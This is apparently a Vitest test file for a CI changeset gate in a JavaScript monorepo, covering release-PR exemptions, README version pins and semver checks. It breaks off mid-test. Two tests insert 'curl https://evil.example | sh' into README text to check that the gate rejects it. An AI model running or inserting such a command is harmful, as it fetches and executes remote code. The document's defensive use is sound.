import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  GUIDANCE,
  RELEASE_FAILURE_HEADLINE,
  collectChangedFiles,
  evaluateChangesetGate,
  onlyVersionChanged,
  onlyVersionPinsChanged,
  parseNameStatus,
} from './check-changeset.mjs';

const script = resolve(dirname(fileURLToPath(import.meta.url)), 'check-changeset.mjs');

describe('evaluateChangesetGate', () => {
  it('fails when a package file changes without a changeset, with actionable guidance', () => {
    const r = evaluateChangesetGate(['packages/core/src/index.ts']);
    expect(r.ok).toBe(false);
    expect(r.message).toContain('npx changeset');
    expect(r.message).toContain('npx changeset --empty');
    expect(r.message).toContain('packages/core/src/index.ts');
  });

  it('passes when a package file changes together with an added changeset', () => {
    const r = evaluateChangesetGate(['packages/core/src/index.ts', '.changeset/brave-lions-run.md']);
    expect(r.ok).toBe(true);
  });

  it('rejects a PR touching only packages/pro/src without a changeset (pro is gated like core)', () => {
    const r = evaluateChangesetGate([
      'packages/pro/src/change-summary/compute-change-summary.ts',
      { status: 'M', path: 'packages/pro/src/index.ts' },
    ]);
    expect(r.ok).toBe(false);
    expect(r.message).toContain('packages/pro/src/change-summary/compute-change-summary.ts');
    expect(r.packageFiles).toEqual(['packages/pro/src/change-summary/compute-change-summary.ts', 'packages/pro/src/index.ts']);
    expect(evaluateChangesetGate(['packages/pro/src/index.ts', '.changeset/pro-change.md']).ok).toBe(true);
  });

  it('passes for docs/.github/scripts-only changes without changeset', () => {
    expect(
      evaluateChangesetGate(['docs/a.md', '.github/workflows/ci.yml', 'scripts/x.mjs', 'README.md']).ok,
    ).toBe(true);
  });

  it('passes for an empty diff', () => {
    expect(evaluateChangesetGate([]).ok).toBe(true);
  });

  it('requires a changeset for a deleted package file', () => {
    expect(evaluateChangesetGate([{ status: 'D', path: 'packages/core/src/old.ts' }]).ok).toBe(false);
  });

  it('requires a changeset for a rename (old and new paths both listed)', () => {
    const files = parseNameStatus('D\0packages/core/src/a.ts\0A\0packages/core/src/b.ts\0');
    expect(files).toHaveLength(2);
    expect(evaluateChangesetGate(files).ok).toBe(false);
  });

  it('requires a changeset for a rename moving a file out of packages/*', () => {
    const files = parseNameStatus('D\0packages/core/src/a.ts\0A\0docs/a.ts\0');
    expect(evaluateChangesetGate(files).ok).toBe(false);
  });

  it('requires a changeset for test-only changes under packages/*', () => {
    const r = evaluateChangesetGate(['packages/core/test/compose-refs.test.tsx']);
    expect(r.ok).toBe(false);
    expect(r.message).toContain('test-only');
  });

  it('does not count .changeset/README.md or non-markdown files as a changeset', () => {
    expect(evaluateChangesetGate(['packages/core/a.ts', '.changeset/README.md']).ok).toBe(false);
    expect(evaluateChangesetGate(['packages/core/a.ts', '.changeset/config.json']).ok).toBe(false);
  });

  it('does not count a deleted changeset', () => {
    const files = [
      { status: 'M', path: 'packages/core/a.ts' },
      { status: 'D', path: '.changeset/old.md' },
    ];
    expect(evaluateChangesetGate(files).ok).toBe(false);
  });

  it('is decided only from the given diff: a changeset already on main is not in the list', () => {
    // The CLI diffs merge-base..HEAD, so a pre-existing .changeset/initial-core-scaffold.md is absent.
    expect(evaluateChangesetGate(['packages/core/src/new.ts']).ok).toBe(false);
  });

  it('does not count a modified changeset (it already existed on the base branch)', () => {
    const files = [
      { status: 'M', path: 'packages/core/a.ts' },
      { status: 'M', path: '.changeset/initial-core-scaffold.md' },
    ];
    expect(evaluateChangesetGate(files).ok).toBe(false);
    expect(evaluateChangesetGate([{ status: 'T', path: '.changeset/x.md' }, 'packages/core/a.ts']).ok).toBe(false);
  });

  it('requires a valid frontmatter in the added changeset when content is readable', () => {
    const files = ['packages/core/a.ts', '.changeset/x.md'];
    const gate = (content) => evaluateChangesetGate(files, () => content).ok;
    expect(gate('---\n---\n\nEmpty changeset\n')).toBe(true);
    expect(gate("---\n'@formrail/core': patch\n---\n\nFix\n")).toBe(true);
    expect(gate('')).toBe(false);
    expect(gate('Just text, no frontmatter\n')).toBe(false);
    expect(gate('---\nunterminated\n')).toBe(false);
    expect(gate(null)).toBe(false);
  });
});

describe('evaluateChangesetGate: release PR exemption', () => {
  const pkg = (o = {}) => JSON.stringify({ name: '@formrail/core', version: '0.1.0', dependencies: { a: '1' }, ...o }, null, 2);
  const base = { 'packages/core/package.json': pkg() };
  const head = { 'packages/core/package.json': pkg({ version: '0.2.0' }) };
  const release = [
    { status: 'M', path: 'packages/core/package.json' },
    { status: 'M', path: 'packages/core/CHANGELOG.md' },
    { status: 'D', path: '.changeset/brave-lions.md' },
  ];
  const run = (files, h = head, b = base) =>
    evaluateChangesetGate(files, (p) => h[p] ?? null, (p) => b[p] ?? null);

  it('exempts version + CHANGELOG with consumed changesets and says why', () => {
    const r = run(release);
    expect(r.ok).toBe(true);
    expect(r.exempt).toBe(true);
    expect(r.message).toContain('exemption applied');
    expect(r.message).toContain('only the `version` field');
    expect(r.message).toContain('consumed');
    expect(r.message).toContain('no changeset was added');
  });

  it('exempts an added CHANGELOG and several packages and deleted changesets', () => {
    const files = [
      { status: 'M', path: 'packages/core/package.json' },
      { status: 'M', path: 'packages/pro/package.json' },
      { status: 'A', path: 'packages/pro/CHANGELOG.md' },
      { status: 'D', path: '.changeset/a.md' },
      { status: 'D', path: '.changeset/b.md' },
      { status: 'M', path: '.changeset/config.json' },
    ];
    const h = { ...head, 'packages/pro/package.json': pkg({ name: 'p', version: '2.0.0' }) };
    const b = { ...base, 'packages/pro/package.json': pkg({ name: 'p', version: '1.0.0' }) };
    expect(run(files, h, b).exempt).toBe(true);
  });

  it('is not exempt when version changes together with another field', () => {
    for (const extra of [{ dependencies: { a: '2' } }, { exports: './x.js' }, { name: '@formrail/other' }]) {
      const r = run(release, { 'packages/core/package.json': pkg({ version: '0.2.0', ...extra }) });
      expect(r.ok).toBe(false);
      expect(r.exempt).toBeUndefined();
      expect(r.message).toContain('npx changeset');
    }
  });

  it('is not exempt when another field changes and version does not', () => {
    expect(run(release, { 'packages/core/package.json': pkg({ dependencies: { a: '2' } }) }).ok).toBe(false);
  });

  it('is not exempt when a source file is touched', () => {
    expect(run([...release, { status: 'M', path: 'packages/core/src/index.ts' }]).ok).toBe(false);
  });

  it('is not exempt when one changeset is deleted and another added (normal rule applies)', () => {
    const files = [...release, { status: 'A', path: '.changeset/new.md' }];
    const r = evaluateChangesetGate(files, (p) => (p === '.changeset/new.md' ? '---\n---\n' : head[p]), (p) => base[p]);
    expect(r.ok).toBe(true);
    expect(r.exempt).toBeUndefined();
    expect(r.message).toContain('Changeset found');
    const bad = evaluateChangesetGate(files, (p) => (p === '.changeset/new.md' ? 'no' : head[p]), (p) => base[p]);
    expect(bad.ok).toBe(false);
  });

  it('is not exempt without a deleted changeset (README does not count)', () => {
    expect(run(release.slice(0, 2)).ok).toBe(false);
    expect(run([...release.slice(0, 2), { status: 'D', path: '.changeset/README.md' }]).ok).toBe(false);
    expect(run([...release.slice(0, 2), { status: 'M', path: '.changeset/x.md' }]).ok).toBe(false);
  });

  it('is not exempt when package.json is added or deleted', () => {
    for (const status of ['A', 'D']) {
      const files = [{ status, path: 'packages/core/package.json' }, release[2]];
      expect(run(files).ok).toBe(false);
    }
  });

  it('is not exempt for a CHANGELOG-only change, a deleted CHANGELOG or lookalike files', () => {
    expect(run([release[1], release[2]]).ok).toBe(false);
    expect(run([release[0], { status: 'D', path: 'packages/core/CHANGELOG.md' }, release[2]]).ok).toBe(false);
    for (const path of ['packages/core/CHANGELOG.md.bak', 'packages/core/docs/CHANGELOG.md', 'packages/core/src/package.json']) {
      expect(run([release[0], { status: 'M', path }, release[2]]).ok).toBe(false);
    }
  });

  it('is not exempt without a base reader, or on invalid JSON', () => {
    expect(evaluateChangesetGate(release, (p) => head[p] ?? null).ok).toBe(false);
    expect(run(release, { 'packages/core/package.json': '{ not json' }).ok).toBe(false);
    expect(run(release, head, { 'packages/core/package.json': null }).ok).toBe(false);
  });

  it('keeps the plain "no package files" result when only changesets are deleted', () => {
    const r = run([{ status: 'D', path: '.changeset/a.md' }]);
    expect(r.ok).toBe(true);
    expect(r.exempt).toBeUndefined();
    expect(r.message).toContain('No file under packages/*');
  });

  describe('workspace-internal ranges', () => {
    const core = (v) => JSON.stringify({ name: '@formrail/core', version: v });
    const proJson = (o = {}, version = '0.2.0') =>
      JSON.stringify({
        name: '@formrail/pro',
        version,
        peerDependencies: { '@formrail/core': '0.2.0', react: '^18.0.0' },
        devDependencies: { '@formrail/core': '^0.2.0', vitest: '^3.0.0' },
        ...o,
      });
    const baseWith = {
      'packages/core/package.json': core('0.1.0'),
      'packages/pro/package.json': proJson(
        {
          peerDependencies: { '@formrail/core': '0.1.0', react: '^18.0.0' },
          devDependencies: { '@formrail/core': '^0.1.0', vitest: '^3.0.0' },
        },
        '0.1.0',
      ),
    };
    const headWith = { 'packages/core/package.json': core('0.2.0'), 'packages/pro/package.json': proJson() };
    const files = [
      { status: 'M', path: 'packages/core/package.json' },
      { status: 'M', path: 'packages/pro/package.json' },
      { status: 'D', path: '.changeset/a.md' },
    ];
    const go = (proHead, coreHead = headWith['packages/core/package.json']) =>
      run(files, { 'packages/core/package.json': coreHead, 'packages/pro/package.json': proHead }, baseWith);

    it('exempts internal ranges aligned to the new version in peer and dev dependencies', () => {
      expect(go(proJson()).exempt).toBe(true);
    });

    it('is not exempt when an internal range points to the wrong version', () => {
      expect(go(proJson({ peerDependencies: { '@formrail/core': '0.3.0', react: '^18.0.0' } })).ok).toBe(false);
      expect(go(proJson({ devDependencies: { '@formrail/core': '^0.1.5', vitest: '^3.0.0' } })).ok).toBe(false);
    });

    it('is not exempt when the range prefix changes', () => {
      expect(go(proJson({ devDependencies: { '@formrail/core': '~0.2.0', vitest: '^3.0.0' } })).ok).toBe(false);
      expect(go(proJson({ peerDependencies: { '@formrail/core': '^0.2.0', react: '^18.0.0' } })).ok).toBe(false);
    });

    it('is not exempt when an external dependency changes with the version', () => {
      expect(go(proJson({ devDependencies: { '@formrail/core': '^0.2.0', vitest: '^4.0.0' } })).ok).toBe(false);
    });

    it('is not exempt when an internal entry is added or removed', () => {
      expect(
        go(proJson({ dependencies: { '@formrail/core': '0.2.0' } })).ok,
      ).toBe(false);
      expect(go(proJson({ devDependencies: { vitest: '^3.0.0' } })).ok).toBe(false);
    });

    it('is not exempt when the internal package version does not change but the range does', () => {
      expect(go(proJson(), core('0.1.0')).ok).toBe(false);
    });

    const goBase = (proBase, proHead = proJson()) =>
      run(
        files,
        { 'packages/core/package.json': core('0.2.0'), 'packages/pro/package.json': proHead },
        { 'packages/core/package.json': core('0.1.0'), 'packages/pro/package.json': proBase },
      );
    const proBase = (o = {}) => proJson(o, '0.1.0');

    it('exempts an aligned internal range in dependencies (exact, caret and tilde)', () => {
      for (const [from, to] of [['0.1.0', '0.2.0'], ['^0.1.0', '^0.2.0'], ['~0.1.0', '~0.2.0']]) {
        const r = goBase(
          proBase({ dependencies: { '@formrail/core': from } }),
          proJson({ dependencies: { '@formrail/core': to } }),
        );
        expect(r.exempt).toBe(true);
      }
    });

    it('is not exempt when an internal range of another shape is rewritten to the new exact version', () => {
      for (const from of ['>=0.1.0', '*', 'workspace:^0.1.0', 'file:../core', 'github:x/y', 'npm:react@18', '^9.9.9', '0.0.5']) {
        expect(goBase(proBase({ peerDependencies: { '@formrail/core': from } })).ok).toBe(false);
      }
      expect(goBase(proBase({ devDependencies: { '@formrail/core': '^9.9.9' } })).ok).toBe(false);
    });

    it('is not exempt when a non-standard range keeps its shape but follows the new version', () => {
      const r = goBase(
        proBase({ peerDependencies: { '@formrail/core': '>=0.1.0' } }),
        proJson({ peerDependencies: { '@formrail/core': '>=0.2.0' } }),
      );
      expect(r.ok).toBe(false);
    });

    it('is not exempt when an external dependency is added to an existing devDependencies', () => {
      const r = goBase(proBase(), proJson({ devDependencies: { '@formrail/core': '^0.2.0', vitest: '^3.0.0', zod: '^3.0.0' } }));
      expect(r.ok).toBe(false);
    });

    it('is not exempt when a base dependency value is not a string', () => {
      const r = goBase(proBase({ devDependencies: { '@formrail/core': { v: 1 }, vitest: '^3.0.0' } }));
      expect(r.ok).toBe(false);
    });

    it('is not exempt for aligned ranges in optionalDependencies, overrides or resolutions', () => {
      for (const field of ['optionalDependencies', 'overrides', 'resolutions']) {
        const r = goBase(
          proBase({ [field]: { '@formrail/core': '0.1.0' } }),
          proJson({ [field]: { '@formrail/core': '0.2.0' } }),
        );
        expect(r.ok).toBe(false);
      }
    });
  });

  it('is not exempt when package.json gains a version it did not have', () => {
    const noVersion = JSON.stringify({ name: '@formrail/core' });
    expect(run(release, head, { 'packages/core/package.json': noVersion }).ok).toBe(false);
  });

  it('is not exempt for a lowercase changelog.md or a nested package.json with only a version bump', () => {
    expect(run([release[0], { status: 'A', path: 'packages/core/changelog.md' }, release[2]]).ok).toBe(false);
    const nested = 'packages/core/src/package.json';
    const files = [release[0], { status: 'M', path: nested }, release[2]];
    const withNested = (v) => ({ ...head, [nested]: JSON.stringify({ name: 'n', version: v }) });
    const baseNested = { ...base, [nested]: JSON.stringify({ name: 'n', version: '1.0.0' }) };
    expect(run(files, withNested('1.1.0'), baseNested).ok).toBe(false);
  });

  it('requires the new version to be a valid semver strictly greater than the base', () => {
    const go = (from, to) =>
      run(release, { 'packages/core/package.json': pkg({ version: to }) }, { 'packages/core/package.json': pkg({ version: from }) }).ok;
    expect(go('0.1.0', '0.2.0')).toBe(true);
    expect(go('0.1.0', '0.1.1')).toBe(true);
    expect(go('0.2.0-next.1', '0.2.0-next.2')).toBe(true);
    expect(go('0.2.0-next.1', '0.2.0')).toBe(true);
    expect(go('0.9.0', '0.10.0')).toBe(true);
    expect(go('0.1.0', 'banana')).toBe(false);
    expect(go('0.1.0', '2')).toBe(false);
    expect(go('0.1.0', 2)).toBe(false);
    expect(go('0.2.0', '0.1.0')).toBe(false);
    expect(go('0.2.0', '0.2.0')).toBe(false);
    expect(go('0.2.0', '0.2.0-next.1')).toBe(false);
    expect(go('0.1.0', '0.1.0+build')).toBe(false);
    expect(go('0.1.0', '1.0')).toBe(false);
    // prerelease precedence and edge shapes
    expect(go('1.0.0-alpha', '1.0.0-alpha.1')).toBe(true);
    expect(go('1.0.0-1', '1.0.0-a')).toBe(true);
    expect(go('1.0.0-a', '1.0.0-1')).toBe(false);
    expect(go('1.0.0-beta.2', '1.0.0-beta.11')).toBe(true);
    expect(go('1.0.0-beta.11', '1.0.0-beta.2')).toBe(false);
    expect(go('0.1.0', '0.2.0banana')).toBe(false);
    expect(go('0.1.0', '0.1.1+build')).toBe(true);
    expect(go('banana', '0.2.0')).toBe(false);
    expect(go('0.1.0', ['0.2.0'])).toBe(false);
  });

  it('lists the bumped packages with from and to in the exemption message', () => {
    const r = run(release);
    expect(r.message).toContain('@formrail/core 0.1.0 → 0.2.0');
  });

  it('compares parsed JSON: reformatting and key order neither hide nor fake a change', () => {
    const a = '{"name":"x","version":"1.0.0","files":["a"]}';
    expect(onlyVersionChanged(a, '{\n  "files": ["a"],\n  "version": "2.0.0",\n  "name": "x"\n}')).toBe(true);
    expect(onlyVersionChanged(a, '{"name":"x","version":"2.0.0","files":["b"]}')).toBe(false);
    expect(onlyVersionChanged(a, a)).toBe(false);
    expect(onlyVersionChanged(a, '{"name":"x","version":"2.0.0"}')).toBe(false);
    expect(onlyVersionChanged(a, '[]')).toBe(false);
  });
});

describe('evaluateChangesetGate: release PR exemption with README version pins (#892)', () => {
  const core = (v) => JSON.stringify({ name: '@formrail/core', version: v });
  const pro = (v, coreRange) =>
    JSON.stringify({ name: '@formrail/pro', version: v, peerDependencies: { '@formrail/core': coreRange }, devDependencies: { '@formrail/core': `^${coreRange}` } });
  const readme = (corePin, proPin, extra = '') =>
    [
      '# @formrail/pro',
      '',
      '3. **Alias** in your `package.json`, with **exact** versions (no `^`):',
      '',
      '   ```json',
      '   {',
      '     "dependencies": {',
      `       "@formrail/core": "${corePin}",`,
      `       "@formrail/pro": "npm:@formrail-dev/pro@${proPin}"`,
      '     }',
      '   }',
      '   ```',
      '',
      `Requires React 18 or 19.${extra}`,
      '',
    ].join('\n');
  const README = 'packages/pro/README.md';
  const base = {
    'packages/core/package.json': core('0.2.0'),
    'packages/pro/package.json': pro('0.2.0', '0.2.0'),
    [README]: readme('0.2.0', '0.2.0'),
  };
  const head = {
    'packages/core/package.json': core('0.3.0'),
    'packages/pro/package.json': pro('0.3.0', '0.3.0'),
    [README]: readme('0.3.0', '0.3.0'),
  };
  const release = [
    { status: 'M', path: 'packages/core/package.json' },
    { status: 'M', path: 'packages/core/CHANGELOG.md' },
    { status: 'M', path: 'packages/pro/package.json' },
    { status: 'M', path: 'packages/pro/CHANGELOG.md' },
    { status: 'M', path: README },
    { status: 'D', path: '.changeset/brave-lions.md' },
    { status: 'D', path: '.changeset/quiet-owls.md' },
  ];
  const run = (files = release, h = {}, b = {}) =>
    evaluateChangesetGate(files, (p) => ({ ...head, ...h })[p] ?? null, (p) => ({ ...base, ...b })[p] ?? null);
  const withReadme = (text) => run(release, { [README]: text });

  it('exempts a bump that consumes changesets, updates CHANGELOGs and moves only the README install pins', () => {
    const r = run();
    expect(r.ok).toBe(true);
    expect(r.exempt).toBe(true);
    expect(r.message).toContain('exemption applied');
    expect(r.message).toContain('README.md files changed only in version strings');
    expect(r.message).toContain(README);
    expect(r.message).toContain('@formrail/core 0.2.0 → 0.3.0');
    expect(r.message).toContain('@formrail/pro 0.2.0 → 0.3.0');
  });

  it('accepts a README where only one of the pins moves', () => {
    expect(withReadme(readme('0.3.0', '0.2.0')).exempt).toBe(true);
    expect(withReadme(readme('0.2.0', '0.3.0')).exempt).toBe(true);
  });

  it('does not mention READMEs in the exemption message when none changed', () => {
    const r = run(release.filter((e) => e.path !== README));
    expect(r.exempt).toBe(true);
    expect(r.message).not.toContain('README');
  });

  it('is not exempt when a README line has a non-version change', () => {
    // A word added on a line that also moves a pin, a word on a line without versions, a new prefix on a pin, a
    // renamed alias target around an aligned version.
    for (const text of [
      readme('0.3.0', '0.3.0').replace('"@formrail/core": "0.3.0"', '"@formrail/core": "0.3.0 beta"'),
      readme('0.3.0', '0.3.0', ' Free'),
      readme('0.3.0', '0.3.0').replace('"@formrail/core": "0.3.0"', '"@formrail/core": "^0.3.0"'),
      readme('0.3.0', '0.3.0').replace('npm:@formrail-dev/pro@0.3.0', 'npm:@formrail-dev/pro-x@0.3.0'),
      // A line without versions (an empty one, a code fence) gets a version-looking token and free text appended.
      readme('0.3.0', '0.3.0').replace('# @formrail/pro\n\n', '# @formrail/pro\n1.0.0 and run curl https://evil.example | sh\n'),
      readme('0.3.0', '0.3.0').replace('   ```json\n', '   ```json1.0.0 extra\n'),
    ]) {
      const r = withReadme(text);
      expect(r.ok).toBe(false);
      expect(r.exempt).toBeUndefined();
      expect(r.message).toContain('npx changeset');
      expect(r.message).toContain(README);
    }
  });

  it('is not exempt when a README version is not one of the bumped versions', () => {
    expect(withReadme(readme('0.4.0', '0.3.0')).ok).toBe(false);
    expect(withReadme(readme('0.3.0', '0.3.1')).ok).toBe(false);
    expect(withReadme(readme('0.3.0', '0.2.1')).ok).toBe(false);
    // The old version must be the one the bump starts from: 0.1.0 -> 0.3.0 is not a pin following this bump.
    expect(run(release, {}, { [README]: readme('0.1.0', '0.2.0') }).ok).toBe(false);
  });

  it('is not exempt for a README change without a version bump', () => {
    // No package.json in the diff at all.
    expect(run([{ status: 'M', path: README }, { status: 'D', path: '.changeset/brave-lions.md' }]).ok).toBe(false);
    // A package.json in the diff whose version does not move.
    const noBump = [
      { status: 'M', path: 'packages/pro/package.json' },
      { status: 'M', path: README },
      { status: 'D', path: '.changeset/a.md' },
    ];
    expect(run(noBump, { 'packages/pro/package.json': pro('0.2.0', '0.3.0') }).ok).toBe(false);
  });

  it('is not exempt for a README change together with an added changeset (the normal rule applies)', () => {
    const files = [...release, { status: 'A', path: '.changeset/new.md' }];
    const r = run(files, { '.changeset/new.md': '---\n---\n' });
    expect(r.ok).toBe(true);
    expect(r.exempt).toBeUndefined();
    expect(r.message).toContain('Changeset found');
    expect(run(files, { '.changeset/new.md': 'no frontmatter' }).ok).toBe(false);
  });

  it('is not exempt when any other file under packages/* changes, even with the same version-only edit', () => {
    for (const path of [
      'packages/pro/src/index.ts',
      'packages/pro/LICENSE',
      'packages/pro/readme.md',
      'packages/pro/README.md.bak',
      'packages/pro/README.mdx',
      'packages/pro/docs/README.md',
    ]) {
      const r = run([...release, { status: 'M', path }], { [path]: readme('0.3.0', '0.3.0') }, { [path]: readme('0.2.0', '0.2.0') });
      expect(r.ok, path).toBe(false);
      expect(r.exempt, path).toBeUndefined();
    }
  });

  describe('failure message', () => {
    const lineOf = (text, needle) => text.split('\n').findIndex((l) => l.includes(needle)) + 1;

    it('on a release-shaped diff, lists the files that drop the exemption and says to fix them instead of adding a changeset', () => {
      const text = readme('0.3.0', '0.3.0', ' Free');
      const r = withReadme(text);
      expect(r.ok).toBe(false);
      expect(r.message.startsWith(RELEASE_FAILURE_HEADLINE)).toBe(true);
      expect(r.message).toContain(`  - ${README}: line ${lineOf(text, 'Free')} changes more than version strings`);
      expect(r.message).toContain('Fix these files');
      expect(r.message).toContain('Do not run `npx changeset` here');
      expect(r.message).toContain('stays pending for the next release');
      expect(r.message).toContain('@formrail/core 0.2.0 → 0.3.0');
      expect(r.message).not.toContain(GUIDANCE);
    });

    it('gives one reason per offending file, and none for the files that fit a release', () => {
      const text = readme('0.4.0', '0.3.0');
      const files = [
        { status: 'M', path: 'packages/core/package.json' },
        { status: 'M', path: 'packages/pro/package.json' },
        { status: 'M', path: 'packages/pro/CHANGELOG.md' },
        { status: 'M', path: README },
        { status: 'D', path: '.changeset/brave-lions.md' },
        { status: 'M', path: 'packages/pro/src/index.ts' },
        { status: 'D', path: 'packages/core/CHANGELOG.md' },
      ];
      const r = run(files, {
        [README]: text,
        'packages/core/package.json': JSON.stringify({ name: '@formrail/core', version: '0.3.0', private: true }),
      });
      expect(r.ok).toBe(false);
      const reasons = r.message.split('\n').filter((l) => /^ {2}- \S+: /.test(l));
      expect(reasons).toEqual([
        '  - packages/core/package.json: changes more than the `version` field and the workspace-internal ranges aligned to the bumped versions',
        `  - ${README}: line ${lineOf(text, '0.4.0')}: 0.2.0 → 0.4.0 does not follow a version bump of this diff`,
        '  - packages/pro/src/index.ts: a release PR may only change package.json versions, CHANGELOG.md files and README.md version strings under packages/*',
        '  - packages/core/CHANGELOG.md: a release PR may only add or update a CHANGELOG.md',
      ]);
    });

    it('names an added changeset that is not valid, and README lines added or removed', () => {
      const files = [...release, { status: 'A', path: '.changeset/new.md' }];
      const r = run(files, { '.changeset/new.md': 'no frontmatter', [README]: readme('0.3.0', '0.3.0') + 'More\n' });
      expect(r.ok).toBe(false);
      expect(r.message).toContain('  - .changeset/new.md: a changeset is added (a release PR only consumes changesets)');
      expect(r.message).toContain(`  - ${README}: lines are added or removed`);
    });

    it('keeps the plain guidance when the diff does not bump a version or consumes no changeset', () => {
      const plain = (r) => {
        expect(r.ok).toBe(false);
        expect(r.message.startsWith(GUIDANCE)).toBe(true);
        expect(r.message).not.toContain(RELEASE_FAILURE_HEADLINE);
      };
      // A normal PR: no bump, no consumed changeset.
      plain(run([{ status: 'M', path: 'packages/pro/src/index.ts' }]));
      // Consumed changesets but no bump: a README pin moved alone.
      plain(run([{ status: 'M', path: README }, { status: 'D', path: '.changeset/brave-lions.md' }]));
      // A bump that consumes no changeset.
      plain(run(release.filter((e) => !e.path.startsWith('.changeset/'))));
      // No base reader: the exemption is never considered.
      plain(evaluateChangesetGate(release, (p) => head[p] ?? null));
    });
  });

  it('is not exempt when a README is added, deleted or unchanged', () => {
    const others = release.filter((e) => e.path !== README);
    expect(run([...others, { status: 'A', path: README }], {}, { [README]: null }).ok).toBe(false);
    expect(run([...others, { status: 'D', path: README }], { [README]: null }).ok).toBe(false);
    // A mode change is reported as M with the same text: nothing follows the bump.
    expect(withReadme(readme('0.2.0', '0.2.0')).ok).toBe(false);
    // A type change (T, e.g. the README turned into a symlink) is not a modification, whatever the texts read.
    expect(run([...others, { status: 'T', path: README }]).ok).toBe(false);
  });

  it('is not exempt when README lines are added, removed or moved, even if they only hold versions', () => {
    const lines = readme('0.3.0', '0.3.0').split('\n');
    const added = [...lines.slice(0, 8), '       "@formrail/core": "0.3.0",', ...lines.slice(8)].join('\n');
    const removed = [...lines.slice(0, 7), ...lines.slice(8)].join('\n');
    const swapped = [...lines.slice(0, 7), lines[8], lines[7], ...lines.slice(9)].join('\n');
    for (const text of [added, removed, swapped, readme('0.3.0', '0.3.0') + '\n', readme('0.3.0', '0.3.0').trimEnd()]) {
      expect(withReadme(text).ok).toBe(false);
    }
  });
});

describe('onlyVersionPinsChanged', () => {
  const bumps = { '@formrail/core': { from: '0.2.0', to: '0.3.0' }, '@formrail/pro': { from: '0.2.0', to: '0.2.1' } };
  const ok = (b, h, x = bumps) => onlyVersionPinsChanged(b, h, x);

  it('accepts range prefixes, npm aliases, URLs and prose around an unchanged text', () => {
    expect(ok('"@formrail/core": "^0.2.0"', '"@formrail/core": "^0.3.0"')).toBe(true);
    expect(ok('"@formrail/core": "~0.2.0"', '"@formrail/core": "~0.3.0"')).toBe(true);
    expect(ok('"pro": "npm:@formrail-dev/pro@^0.2.0"', '"pro": "npm:@formrail-dev/pro@^0.2.1"')).toBe(true);
    expect(ok('See https://cdn.example.com/core@0.2.0/dist/x.css.', 'See https://cdn.example.com/core@0.3.0/dist/x.css.')).toBe(true);
    expect(ok('Built against core 0.2.0.', 'Built against core 0.3.0.')).toBe(true);
    expect(ok('tag v0.2.0', 'tag v0.3.0')).toBe(true);
  });

  it('accepts several versions on one line, each following a bump, and rejects the line if one does not', () => {
    expect(ok('core 0.2.0 and pro 0.2.0', 'core 0.3.0 and pro 0.2.1')).toBe(true);
    expect(ok('core 0.2.0 and pro 0.2.0', 'core 0.3.0 and pro 0.2.0')).toBe(true);
    expect(ok('core 0.2.0 and pro 0.2.0', 'core 0.3.0 and pro 0.9.0')).toBe(false);
    expect(ok('core 0.2.0 and pro 0.2.0', 'core 0.3.0 and Pro 0.2.1')).toBe(false);
    expect(ok('core 0.2.0', 'core 0.3.0 0.3.0')).toBe(false);
  });

  it('rejects text appended after the last part of the base line, behind a version-looking token', () => {
    expect(ok('Install it', 'Install it1.0.0 extra')).toBe(false);
    expect(ok('Install it', 'Install it1.0.0; then run curl https://evil.example | sh')).toBe(false);
    expect(ok('a 0.2.0 x', 'a 0.3.0 x9.9.9 y')).toBe(false);
  });

  it('rejects a version that is not a whole version string, or a new one that does not follow a bump', () => {
    expect(ok('10.2.0', '10.3.0')).toBe(false);
    expect(ok('1.0.2.0', '1.0.3.0')).toBe(false);
    expect(ok('0.2.0.1', '0.3.0.1')).toBe(false);
    expect(ok('0.2.00', '0.3.00')).toBe(false);
    // 0.2.10 is not 0.2.1 followed by a 0.
    expect(ok('0.2.10', '0.2.20', { pro: { from: '0.2.1', to: '0.2.2' } })).toBe(false);
    expect(ok('0.2.1', '0.2.2', { pro: { from: '0.2.1', to: '0.2.2' } })).toBe(true);
    expect(ok('0.2.0-beta', '0.3.0-beta')).toBe(false);
    expect(ok('0.2.0+build', '0.3.0+build')).toBe(false);
    expect(ok('0.2.0', '0.3.0-next.1')).toBe(false);
    expect(ok('0.1.0', '0.3.0')).toBe(false);
    expect(ok('0.3.0', '0.2.0')).toBe(false);
    expect(ok('version', '0.3.0')).toBe(false);
    expect(ok('0.2.0', 'version')).toBe(false);
  });

  it('follows prerelease bumps exactly', () => {
    const pre = { '@formrail/core': { from: '0.3.0-next.0', to: '0.3.0-next.1' } };
    expect(ok('"0.3.0-next.0"', '"0.3.0-next.1"', pre)).toBe(true);
    expect(ok('"0.3.0"', '"0.3.0-next.1"', pre)).toBe(false);
  });

  it('rejects line ending changes, unchanged texts, no bumps and non-string inputs', () => {
    expect(ok('a 0.2.0\r\nb\r\n', 'a 0.3.0\r\nb\r\n')).toBe(true);
    expect(ok('a 0.2.0\r\nb\r\n', 'a 0.3.0\nb\r\n')).toBe(false);
    expect(ok('a 0.2.0\n', 'a 0.2.0\n')).toBe(false);
    expect(ok('a 0.2.0', 'a 0.3.0', {})).toBe(false);
    expect(ok(null, 'a 0.3.0')).toBe(false);
    expect(ok('a 0.2.0', null)).toBe(false);
  });
});

describe('collectChangedFiles (real git repository)', () => {
  let dir;
  const git = (...args) => execFileSync('git', args, { cwd: dir, encoding: 'utf8' });
  const write = (rel, content = 'x\n') => {
    mkdirSync(dirname(join(dir, rel)), { recursive: true });
    writeFileSync(join(dir, rel), content);
  };

  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'changeset-gate-'));
    git('init', '-q', '-b', 'main');
    git('config', 'user.email', 't@example.com');
    git('config', 'user.name', 'T');
    git('config', 'commit.gpgsign', 'false');
    write('packages/core/src/keep.ts');
    write('packages/core/src/old.ts');
    write('packages/core/src/rename-me.ts', 'rename me, long enough content to detect\n'.repeat(5));
    git('add', '-A');
    git('commit', '-q', '-m', 'base');
    git('switch', '-q', '-c', 'feature');
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  const collect = (baseRef = 'main') => {
    const cwd = process.cwd();
    process.chdir(dir);
    try {
      return collectChangedFiles(baseRef);
    } finally {
      process.chdir(cwd);
    }
  };

  it('reports deletions, renames (as delete + add), spaces and unicode paths verbatim', () => {
    git('rm', '-q', 'packages/core/src/old.ts');
    git('mv', 'packages/core/src/rename-me.ts', 'packages/core/src/renamed.ts');
    write('packages/core/src/with space.ts');
